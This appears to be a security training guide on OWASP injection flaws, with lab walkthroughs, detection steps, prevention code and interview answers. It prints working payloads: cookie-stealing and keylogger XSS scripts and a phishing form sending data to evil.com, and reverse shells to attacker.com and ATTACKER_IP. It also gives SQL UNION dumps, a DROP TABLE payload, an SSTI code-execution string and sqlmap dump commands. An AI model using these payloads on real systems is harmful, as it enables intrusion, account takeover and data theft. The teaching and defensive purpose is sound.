# 💉 A05:2025 — Injection

> **OWASP Top 10 Rank:** #5 (Down from #3 in 2021)
> **Testing Coverage:** 100% of applications tested for injection
> **CVE Count:** Greatest number of CVEs — including XSS (30k+) and SQLi (14k+)
> **Key CWEs:** CWE-79 (XSS), CWE-89 (SQLi), CWE-78 (OS Command Injection), 37 total CWEs

---

## 📋 Table of Contents

1. [What Is Injection?](#-what-is-injection)
2. [Why It Matters](#-why-it-matters)
3. [Core Concepts Explained](#-core-concepts-explained)
4. [Common Injection Types](#-common-injection-types)
5. [Practical Attack Scenarios](#-practical-attack-scenarios)
6. [How to Detect (VAPT Approach)](#-how-to-detect-vapt-approach)
7. [How to Prevent](#-how-to-prevent)
8. [Hands-On Lab Walkthroughs](#-hands-on-lab-walkthroughs)
9. [Interview Q&A](#-interview-qa)
10. [Tools & Resources](#-tools--resources)
11. [Quick Reference Cheat Sheet](#-quick-reference-cheat-sheet)

---

## 🧠 What Is Injection?

**Injection** is a vulnerability that allows an attacker to send untrusted data to an **interpreter** (database, browser, OS shell, LDAP, etc.), which then executes parts of that input as **commands** instead of treating it as data.

### Simple Analogy

Imagine a restaurant order form:

- You write: **"1 pizza"** → Kitchen makes 1 pizza ✅
- Attacker writes: **"1 pizza AND give me access to the kitchen"** → Kitchen executes both! ❌

The form (interpreter) doesn't distinguish between the legitimate order (data) and the malicious instruction (code).

```
┌─────────────────────────────────────────────────────────────────┐
│                  HOW INJECTION WORKS                            │
│                                                                 │
│  User Input ──► Application ──► Interpreter ──► Result          │
│                                                                 │
│  SAFE:                                                          │
│  "John" ──► SELECT * FROM users WHERE name='John' ──► John's   │
│                                                        record   │
│  INJECTED:                                                      │
│  "' OR 1=1--" ──► SELECT * FROM users WHERE name='' OR 1=1--'  │
│                   ──► ALL user records! 🚨                      │
│                                                                 │
│  The input CHANGED the query's meaning (from "find John" to    │
│  "find everyone"). That's injection.                            │
└─────────────────────────────────────────────────────────────────┘
```

---

## 🎯 Why It Matters

| Metric         | Value                                                         |
| -------------- | ------------------------------------------------------------- |
| **OWASP Rank** | #5                                                            |
| **Total CWEs** | 37 CWEs mapped                                                |
| **XSS CVEs**   | 30,000+                                                       |
| **SQLi CVEs**  | 14,000+                                                       |
| **Impact**     | Data theft, RCE, full system compromise, XSS account takeover |

### Real-World Breaches

| Breach                | Year | Injection Type             | Impact                            |
| --------------------- | ---- | -------------------------- | --------------------------------- |
| **Sony Pictures**     | 2011 | SQL Injection              | 1M user accounts stolen           |
| **Heartland Payment** | 2008 | SQL Injection              | 130M credit cards stolen          |
| **British Airways**   | 2018 | XSS / Magecart             | 380K customer card details        |
| **TalkTalk**          | 2015 | SQL Injection              | 157K customer records, £400K fine |
| **Equifax**           | 2017 | Command Injection (Struts) | 147M records exposed              |

---

## 📚 Core Concepts Explained

### 1. The Injection Trinity

```
THREE CONDITIONS FOR INJECTION:
─────────────────────────────────────────────────────

1. UNTRUSTED INPUT
   User-supplied data enters the application
   (forms, URLs, headers, cookies, API params)

2. NO VALIDATION / SANITIZATION
   Application doesn't clean or validate the input

3. DIRECT INTERPRETER USE
   Input is passed directly to an interpreter
   (SQL engine, browser, OS shell, LDAP, etc.)

ALL THREE must be present for injection to work.
Break ANY ONE of these = no injection.
```

### 2. Types of Injection by Interpreter

```
INTERPRETER          │ INJECTION TYPE         │ IMPACT
─────────────────────│────────────────────────│─────────────────
SQL Database         │ SQL Injection          │ Data theft, RCE
Web Browser (DOM)    │ Cross-Site Scripting   │ Session hijack
OS Shell             │ Command Injection      │ Full server control
LDAP Server          │ LDAP Injection         │ Auth bypass
XML Parser           │ XXE / XPath Injection  │ File read, SSRF
NoSQL Database       │ NoSQL Injection        │ Data theft
Template Engine      │ SSTI                   │ Remote Code Exec
ORM Framework        │ ORM Injection          │ Data manipulation
SMTP Server          │ Email Injection        │ Spam/phishing
Expression Language  │ EL/OGNL Injection      │ Remote Code Exec
LLM                  │ Prompt Injection       │ AI manipulation
```

---

## 🔍 Common Injection Types

### Type 1: SQL Injection (SQLi)

```sql
-- ❌ VULNERABLE CODE (string concatenation):
String query = "SELECT * FROM users WHERE username='"
               + userInput + "' AND password='" + passInput + "'";

-- Normal input: username=admin, password=secret
SELECT * FROM users WHERE username='admin' AND password='secret'
-- Returns: admin user (if credentials are correct)

-- Attack input: username=' OR 1=1--, password=anything
SELECT * FROM users WHERE username='' OR 1=1--' AND password='anything'
                                        ^^^^^^^^ ^^
                         Always true!   Comment out rest!
-- Returns: ALL users! Authentication bypassed! 🚨

-- TYPES OF SQL INJECTION:
-- 1. In-band (Classic): Results visible in response
-- 2. Blind (Boolean): True/False differences in response
-- 3. Blind (Time-based): Response time differences
-- 4. Out-of-band: Data sent to attacker's server (DNS, HTTP)
-- 5. Second-order: Stored and executed later
```

#### SQL Injection — Depth Dive

```sql
-- UNION-based SQLi (extract data from other tables):
' UNION SELECT username, password FROM admin_users--

-- Time-based Blind SQLi:
' OR IF(SUBSTRING(database(),1,1)='m', SLEEP(5), 0)--
-- If response takes 5 seconds → first char of DB name is 'm'

-- Error-based SQLi:
' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--
-- Error message leaks the database version!

-- Stacked Queries (multiple statements):
'; DROP TABLE users;--
-- Executes a second query that drops the table!

-- Second-Order SQLi:
-- Step 1: Register with username: admin'--
-- Step 2: Application stores it in DB
-- Step 3: Later, a query uses the stored value unsafely
-- SELECT * FROM users WHERE username='admin'--'
-- The stored value creates an injection!
```

### Type 2: Cross-Site Scripting (XSS)

```html
<!-- THREE TYPES OF XSS: -->

<!-- 1. REFLECTED XSS (Non-persistent) -->
<!-- Payload in URL, reflected in response -->
https://example.com/search?q=
<script>
  alert("XSS");
</script>

<!-- Server responds with: -->
<h2>
  Search results for:
  <script>
    alert("XSS");
  </script>
</h2>
<!-- Browser executes the script! -->

<!-- 2. STORED XSS (Persistent) -->
<!-- Attacker posts a comment containing: -->
<script>
  fetch("https://evil.com/steal?cookie=" + document.cookie);
</script>
<!-- Every user who views the comment sends their cookies to attacker! -->

<!-- 3. DOM-based XSS -->
<!-- JavaScript modifies the DOM with unsanitized input -->
<script>
  // URL: https://example.com/page#<img src=x onerror=alert(1)>
  document.getElementById("output").innerHTML = location.hash.slice(1);
  // Inserts attacker's HTML into the page!
</script>

<!-- REAL-WORLD XSS PAYLOADS: -->
<!-- Cookie theft: -->
<script>
  new Image().src = "https://evil.com/steal?c=" + document.cookie;
</script>

<!-- Keylogger: -->
<script>
  document.onkeypress = function (e) {
    new Image().src = "https://evil.com/log?k=" + e.key;
  };
</script>

<!-- Phishing (fake login form): -->
<div
  style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff;z-index:9999"
>
  <h2>Session expired. Please login again:</h2>
  <form action="https://evil.com/phish">
    <input name="user" placeholder="Email" />
    <input name="pass" type="password" placeholder="Password" />
    <button>Login</button>
  </form>
</div>
```

### Type 3: OS Command Injection

```typescript
import { execSync } from "child_process";

// ❌ VULNERABLE: User input directly in OS command
const domain = req.query.domain; // User input: "example.com; cat /etc/passwd"
require("child_process").execSync(`nslookup ${domain}`);
// Executed: nslookup example.com; cat /etc/passwd
//           ↑ Legitimate        ↑ Attacker's command!

// COMMON SEPARATORS:
// ;  → Sequential execution (Linux)
// && → Execute if previous succeeded
// || → Execute if previous failed
// |  → Pipe output to next command
// `command` → Command substitution
// $(command) → Command substitution
// \n → Newline (URL encoded: %0a)

// ATTACK EXAMPLES:
// ; cat /etc/passwd
// ; whoami
// ; curl https://evil.com/shell.sh | bash
// ; nc -e /bin/bash attacker.com 4444  (reverse shell!)
```

### Type 4: NoSQL Injection

```javascript
// ❌ VULNERABLE: MongoDB query with user input
// Login endpoint
app.post("/login", (req, res) => {
  db.collection("users").findOne({
    username: req.body.username,
    password: req.body.password,
  });
});

// Normal request:
// { "username": "admin", "password": "secret" }

// Attack request (bypass authentication):
// { "username": "admin", "password": { "$ne": "" } }
// This becomes: find where username='admin' AND password != ''
// Returns: admin user without knowing the password! 🚨

// Another attack (extract data):
// { "username": { "$gt": "" }, "password": { "$gt": "" } }
// Returns: first user where username > '' AND password > ''
// = First user in the collection!
```

### Type 5: Server-Side Template Injection (SSTI)

```typescript
import nunjucks from "nunjucks";

// ❌ VULNERABLE: User input in template
app.get("/greet", (req: Request, res: Response) => {
  const name = req.query.name as string;
  const template = `Hello ${name}!`; // User input in template!
  res.send(nunjucks.renderString(template, {}));
});

// Normal: ?name=John → "Hello John!"
// Attack: ?name={{7*7}} → "Hello 49!" (template executed!)
// RCE:    ?name={{range.constructor('return global.process.mainModule.require("child_process").execSync("id")')()}}
//         → "Hello uid=1000(www-data)..."  🚨

// DETECTION PAYLOADS:
// {{7*7}} → 49 (Jinja2, Twig, Nunjucks)
// ${7*7} → 49 (FreeMarker, Velocity)
// #{7*7} → 49 (Thymeleaf)
// {{constructor.constructor('return 1')()}} → 1 (Pug/Jade)
```

---

## 💣 Practical Attack Scenarios

### Scenario 1: SQL Injection — Authentication Bypass

```
STEP-BY-STEP:
─────────────────────────────────────────────────────

1. Target: Login form at https://target.com/login
   Username: [_____________]
   Password: [_____________]

2. Enter payload in username field:
   Username: admin' OR 1=1--
   Password: anything

3. Application builds query:
   SELECT * FROM users
   WHERE username='admin' OR 1=1--' AND password='anything'
                          ^^^^^^^^^^
                    Always true! Rest commented out!

4. Returns first user (usually admin) → Logged in as admin! 🚨

5. More specific bypass:
   Username: admin'--
   Password: (anything)
   Query: SELECT * FROM users WHERE username='admin'--' AND password='...'
   Comments out password check entirely!
```

### Scenario 2: SQL Injection — Data Extraction with UNION

```sql
-- STEP 1: Determine number of columns
' ORDER BY 1-- (OK)
' ORDER BY 2-- (OK)
' ORDER BY 3-- (OK)
' ORDER BY 4-- (ERROR!) → 3 columns

-- STEP 2: Find which columns are displayed
' UNION SELECT 'a','b','c'--
-- Check which of a,b,c appears in the page

-- STEP 3: Extract database version
' UNION SELECT version(),null,null--

-- STEP 4: List all tables
' UNION SELECT table_name,null,null FROM information_schema.tables--

-- STEP 5: List columns in target table
' UNION SELECT column_name,null,null
  FROM information_schema.columns
  WHERE table_name='users'--

-- STEP 6: Dump the data!
' UNION SELECT username,password,email FROM users--
-- Attacker now has all usernames, password hashes, and emails! 🚨
```

### Scenario 3: XSS — Session Hijacking

```
STEP-BY-STEP:
─────────────────────────────────────────────────────

1. Find a stored XSS vulnerability (e.g., comment field)

2. Post a comment containing:
   <script>
     var img = new Image();
     img.src = 'https://evil.com/steal?cookie='
               + encodeURIComponent(document.cookie);
   </script>

3. Every user who views the comment:
   → Browser executes the script
   → Sends their session cookie to evil.com
   → Attacker's server logs:
     "GET /steal?cookie=session_id=abc123def456..."

4. Attacker uses the stolen cookie:
   $ curl -H "Cookie: session_id=abc123def456" \
          https://target.com/dashboard
   → Full access to victim's account! 🚨
```

### Scenario 4: OS Command Injection — Reverse Shell

```
STEP-BY-STEP:
─────────────────────────────────────────────────────

1. Find feature that takes user input for system operation
   Example: DNS lookup tool, PDF generator, file converter

2. Test for command injection:
   Input: example.com; whoami
   Response includes: www-data → Vulnerable!

3. Set up listener on attacker machine:
   $ nc -lvp 4444

4. Send reverse shell payload:
   Input: example.com; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

5. Attacker's terminal:
   Connection from target.com
   www-data@target:~$ ← Full shell access! 🚨

6. Post-exploitation:
   $ cat /etc/passwd
   $ find / -name "*.conf" -readable 2>/dev/null
   $ env  (look for credentials in environment)
```

---

## 🔬 How to Detect (VAPT Approach)

### Testing Methodology

```
PHASE 1: INPUT IDENTIFICATION
─────────────────────────────────────────────────────
□ Map ALL input points:
  - URL parameters (?id=1)
  - POST body (form data, JSON, XML)
  - HTTP headers (User-Agent, Referer, Cookie)
  - File uploads (filename, content)
  - Hidden form fields
  - API parameters

PHASE 2: SQL INJECTION TESTING
─────────────────────────────────────────────────────
Basic tests:
  □ Single quote: '
  □ Double quote: "
  □ Comment: -- , #
  □ Boolean: ' OR 1=1-- , ' AND 1=2--
  □ Time: ' OR SLEEP(5)--
  □ UNION: ' UNION SELECT NULL--
  □ Error-based: ' AND 1=CONVERT(int,'a')--

PHASE 3: XSS TESTING
─────────────────────────────────────────────────────
  □ Basic: <script>alert(1)</script>
  □ Event: <img src=x onerror=alert(1)>
  □ SVG: <svg/onload=alert(1)>
  □ Encoded: %3Cscript%3Ealert(1)%3C/script%3E
  □ DOM: javascript:alert(1)

PHASE 4: COMMAND INJECTION TESTING
─────────────────────────────────────────────────────
  □ Semicolon: ;whoami
  □ Pipe: |whoami
  □ Backtick: `whoami`
  □ Dollar: $(whoami)
  □ Newline: %0awhoami
  □ Time: ;sleep 5

PHASE 5: AUTOMATED SCANNING
─────────────────────────────────────────────────────
  □ Run SQLMap for SQL injection
  □ Run XSSStrike for XSS
  □ Run Commix for command injection
  □ Run SAST tools (Semgrep, SonarQube)
  □ Fuzz all parameters with Burp Intruder
```

### SQLMap Usage

```bash
# Basic SQL injection test
$ sqlmap -u "https://target.com/page?id=1" --batch

# Test POST parameters
$ sqlmap -u "https://target.com/login" \
  --data "username=admin&password=test" --batch

# Enumerate databases
$ sqlmap -u "https://target.com/page?id=1" --dbs

# Enumerate tables
$ sqlmap -u "https://target.com/page?id=1" -D database_name --tables

# Dump data
$ sqlmap -u "https://target.com/page?id=1" \
  -D database_name -T users --dump

# With authentication cookie
$ sqlmap -u "https://target.com/page?id=1" \
  --cookie "session=abc123" --batch
```

---

## 🛡️ How to Prevent

### 1. Parameterized Queries (SQL Injection Prevention)

```typescript
// ❌ VULNERABLE: String concatenation
const query = `SELECT * FROM users WHERE id = ${userId}`;
await db.query(query);

// ✅ SAFE: Parameterized query (Node.js with mysql2/pg)
await db.query("SELECT * FROM users WHERE id = ?", [userId]);

// ✅ SAFE: Using ORM (Sequelize / Prisma)
const user = await User.findByPk(userId);
```

```java
// ❌ VULNERABLE: String concatenation (Java)
String query = "SELECT * FROM users WHERE id = " + userId;
Statement stmt = conn.createStatement();
ResultSet rs = stmt.executeQuery(query);

// ✅ SAFE: PreparedStatement (Java)
String query = "SELECT * FROM users WHERE id = ?";
PreparedStatement pstmt = conn.prepareStatement(query);
pstmt.setInt(1, userId);
ResultSet rs = pstmt.executeQuery();
```

```javascript
// ❌ VULNERABLE: String interpolation (Node.js)
const query = `SELECT * FROM users WHERE id = ${userId}`;
db.query(query);

// ✅ SAFE: Parameterized query (Node.js)
db.query("SELECT * FROM users WHERE id = ?", [userId]);

// ✅ SAFE: Using ORM (Sequelize)
const user = await User.findByPk(userId);
```

### 2. Output Encoding (XSS Prevention)

```javascript
// ❌ VULNERABLE: innerHTML with user input
element.innerHTML = userInput;

// ✅ SAFE: textContent (auto-escapes HTML)
element.textContent = userInput;

// ✅ SAFE: Manual HTML encoding
function escapeHTML(str) {
  return str
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#039;");
}

// ✅ SAFE: Content Security Policy header
// Prevents inline script execution even if XSS exists
// Content-Security-Policy: default-src 'self'; script-src 'self'
```

### 3. Input Validation

```typescript
// ✅ SAFE: Whitelist validation (server-side)
function validateUsername(username: string): string {
  // Only allow alphanumeric, 3-20 chars
  if (!/^[a-zA-Z0-9]{3,20}$/.test(username)) {
    throw new Error("Invalid username");
  }
  return username;
}

function validateEmail(email: string): string {
  // Standard email pattern
  if (!/^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/.test(email)) {
    throw new Error("Invalid email");
  }
  return email;
}

function validateId(userId: unknown): number {
  // Only allow integers
  const id = Number(userId);
  if (!Number.isInteger(id) || id < 1) {
    throw new Error("Invalid ID");
  }
  return id;
}
```

### 4. Command Injection Prevention

```typescript
import { execFileSync } from "child_process";
import dns from "dns/promises";

// ❌ VULNERABLE: exec with user input (shell interpolation)
import { execSync } from "child_process";
execSync(`nslookup ${domain}`);

// ❌ STILL VULNERABLE: template literal in exec
execSync(`nslookup ${domain}`);

// ✅ SAFE: execFile with arguments as array (no shell)
const result = execFileSync("nslookup", [domain], {
  timeout: 10000,
});

// ✅ BEST: Use native library instead of shell command
const addresses = await dns.resolve4(domain);
```

### 5. Content Security Policy (CSP)

```http
# ✅ Strong CSP header to prevent XSS execution
Content-Security-Policy:
  default-src 'self';                    # Only load from same origin
  script-src 'self' 'nonce-abc123';      # Scripts only with nonce
  style-src 'self' 'unsafe-inline';      # Styles from self + inline
  img-src 'self' data: https:;           # Images from various sources
  font-src 'self' https://fonts.gstatic.com;
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';               # Prevent framing (clickjacking)
  base-uri 'self';                      # Prevent base tag injection
  form-action 'self';                   # Forms submit to self only
```

### Prevention Summary Checklist

```
✅ Use parameterized queries / prepared statements (SQLi)
✅ Use context-aware output encoding (XSS)
✅ Implement positive server-side input validation
✅ Use safe APIs instead of shell commands
✅ Deploy Content Security Policy (CSP) headers
✅ Use ORMs/frameworks properly (avoid raw queries)
✅ Integrate SAST/DAST/IAST in CI/CD pipeline
✅ Escape special characters for the specific interpreter
✅ Apply least privilege to database accounts
✅ Sanitize file names for uploads
```

---

## 🧪 Hands-On Lab Walkthroughs

### Lab 1: SQL Injection on DVWA

```
SETUP: docker run -d -p 80:80 vulnerables/web-dvwa
Login: admin/password → Security Level: Low

SQL INJECTION LAB:
1. Navigate to SQL Injection page
2. Enter: 1 → Shows user ID 1 (normal)
3. Enter: 1' OR 1=1#
   → Shows ALL users! SQL injection works!
4. Enter: 1' UNION SELECT user(),database()#
   → Shows current DB user and database name
5. Enter: 1' UNION SELECT table_name,null
   FROM information_schema.tables
   WHERE table_schema=database()#
   → Shows all tables in database
```

### Lab 2: XSS on DVWA

```
XSS (Reflected) LAB:
1. Navigate to XSS (Reflected) page
2. Enter: <script>alert('XSS')</script>
   → Alert box appears! XSS confirmed!
3. Cookie theft:
   <script>new Image().src='http://YOUR_IP:8080/?c='+document.cookie</script>
   → Check your listener for stolen cookies
```

### Lab 3: PortSwigger SQL Injection Labs

```
URL: https://portswigger.net/web-security/sql-injection

LAB: SQL injection vulnerability in WHERE clause
1. Visit the lab URL
2. Click on a category filter
3. Modify URL: /filter?category=Gifts'+OR+1=1--
4. All products displayed → Lab solved!

LAB: Login bypass with SQL injection
1. Enter username: administrator'--
2. Enter password: anything
3. Logged in as administrator → Lab solved!
```

---

## 💬 Interview Q&A

### Q1: What is SQL Injection and how does it work?

**A:** SQL Injection occurs when user input is inserted directly into SQL queries without sanitization. The attacker crafts input that changes the query's logic — e.g., `' OR 1=1--` turns a selective query into one that returns all records. It works because the application treats user input as SQL code instead of data.

### Q2: What is the difference between Reflected, Stored, and DOM-based XSS?

**A:**

- **Reflected:** Payload is in the request (e.g., URL parameter) and reflected in the response. Non-persistent — requires user to click a crafted link.
- **Stored:** Payload is saved on the server (e.g., in a comment/post) and served to all users who view it. Persistent and more dangerous.
- **DOM-based:** Payload is processed entirely in the client-side JavaScript, modifying the DOM without server involvement. The payload is often in URL fragments (#).

### Q3: What are parameterized queries and why do they prevent SQL injection?

**A:** Parameterized queries (prepared statements) separate SQL structure from data. The database engine receives the query template first, then the data separately. Because the data is treated as a literal value (not SQL code), injection is impossible. Example: `SELECT * FROM users WHERE id = ?` with parameter `[1]` — even if someone passes `1 OR 1=1`, it's treated as the literal string "1 OR 1=1", not as SQL logic.

### Q4: How does Content Security Policy (CSP) prevent XSS?

**A:** CSP is an HTTP header that tells the browser which sources of content are allowed to execute. With `script-src 'self'`, the browser will only execute scripts loaded from the same origin — blocking inline scripts and scripts from attacker-controlled domains. Even if an XSS payload is injected into the page, the browser won't execute it because it violates the CSP policy.

### Q5: What is blind SQL injection?

**A:** Blind SQLi occurs when the application doesn't show query results or error messages, but the attacker can still infer information. **Boolean-based:** different responses for true/false conditions (e.g., page content changes). **Time-based:** using SLEEP() — if the response is delayed, the condition is true. Example: `' OR IF(SUBSTRING(database(),1,1)='m', SLEEP(5), 0)--` — 5-second delay confirms the database name starts with 'm'.

### Q6: What is the difference between SQL injection and NoSQL injection?

**A:** SQL injection targets relational databases using SQL syntax (`' OR 1=1`). NoSQL injection targets document databases (MongoDB, CouchDB) using JSON operators (`{"$ne": ""}`, `{"$gt": ""}`). Both exploit the same principle — untrusted input being interpreted as query logic — but use different syntax. Prevention is similar: validate input, use parameterized APIs, avoid concatenating user input into queries.

### Q7: What is Server-Side Template Injection (SSTI)?

**A:** SSTI occurs when user input is embedded directly into a server-side template (Jinja2, Twig, FreeMarker, etc.) and the template engine processes it. If an attacker injects template expressions like `{{7*7}}`, and the output is `49`, the engine is executing the expression. This can escalate to Remote Code Execution by accessing Python/Java internal objects through the template context.

### Q8: How would you test for injection vulnerabilities in a VAPT engagement?

**A:** 1) Map all input points (URL params, POST data, headers, cookies), 2) Inject basic test payloads (single quote, `<script>`, `;whoami`), 3) Observe responses for errors, reflected content, or timing differences, 4) Use automated tools (SQLMap, XSSStrike, Commix, Burp Scanner), 5) Check for blind injection via timing/boolean differences, 6) Review source code with SAST tools (Semgrep), 7) Test ORM and framework-specific injection patterns, 8) Verify fixes with re-testing.

---

## 🛠️ Tools & Resources

### Testing Tools

| Tool           | Purpose                               | Type  |
| -------------- | ------------------------------------- | ----- |
| **SQLMap**     | Automated SQL injection               | CLI   |
| **Burp Suite** | Web vulnerability scanner             | Proxy |
| **XSSStrike**  | XSS detection and exploitation        | CLI   |
| **Commix**     | Command injection exploitation        | CLI   |
| **OWASP ZAP**  | Web vulnerability scanner             | Proxy |
| **Semgrep**    | SAST — code-level injection detection | CLI   |
| **tplmap**     | SSTI exploitation                     | CLI   |
| **NoSQLMap**   | NoSQL injection                       | CLI   |
| **DalFox**     | Advanced XSS scanner                  | CLI   |
| **ffuf**       | Fuzzer for parameter testing          | CLI   |

### Practice Labs

| Lab                         | URL                                       |
| --------------------------- | ----------------------------------------- |
| **PortSwigger Web Academy** | https://portswigger.net/web-security      |
| **DVWA**                    | https://github.com/digininja/DVWA         |
| **SQLi-labs**               | https://github.com/Audi-1/sqli-labs       |
| **OWASP Juice Shop**        | https://owasp.org/www-project-juice-shop/ |
| **XSS Game (Google)**       | https://xss-game.appspot.com/             |
| **HackTheBox**              | https://www.hackthebox.com                |

### References

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP Input Validation Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)
- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

## 📌 Quick Reference Cheat Sheet

```
┌─────────────────────────────────────────────────────────────────┐
│               INJECTION — QUICK REFERENCE                       │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  INJECTION TYPE   │ TEST PAYLOAD        │ PREVENTION            │
│  ──────────────── │ ─────────────────── │ ──────────────────── │
│  SQL Injection    │ ' OR 1=1--          │ Parameterized queries │
│  XSS (Reflected)  │ <script>alert(1)    │ Output encoding + CSP│
│  XSS (Stored)     │ <img onerror=...>   │ Sanitize + encode    │
│  Command Inj.     │ ;whoami             │ Avoid shell, use APIs│
│  NoSQL Injection  │ {"$ne":""}          │ Validate + sanitize  │
│  SSTI             │ {{7*7}}             │ Never concat in tmpl │
│  LDAP Injection   │ *)(uid=*))(|...     │ Escape LDAP chars    │
│  XPath Injection  │ ' or '1'='1        │ Parameterized XPath  │
│                                                                 │
│  GOLDEN RULES:                                                  │
│  ✅ Parameterize ALL queries (never concatenate)               │
│  ✅ Encode ALL output (context-aware)                          │
│  ✅ Validate ALL input (whitelist, server-side)                │
│  ✅ Use safe APIs (avoid interpreters when possible)           │
│  ✅ Deploy CSP headers                                         │
│  ✅ SAST + DAST in CI/CD                                       │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

> **Previous:** [← A04:2025 — Cryptographic Failures](./4-cryptographic_failures.md)
> **Next:** [A06:2025 — Insecure Design →](./6-insecure_design.md)
